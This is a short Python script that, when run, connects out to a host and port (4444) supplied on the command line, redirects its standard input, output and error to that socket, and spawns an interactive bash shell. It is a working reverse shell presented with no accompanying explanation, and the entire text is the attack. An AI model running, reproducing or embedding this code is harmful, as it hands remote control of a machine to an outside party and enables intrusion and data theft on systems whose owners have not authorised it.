#!/usr/bin/env python3
import pty, socket, os, sys
s = socket.socket(); s.connect((sys.argv[1], 4444))
[os.dup2(s.fileno(), fd) for fd in (0, 1, 2)]
pty.spawn("/bin/bash")
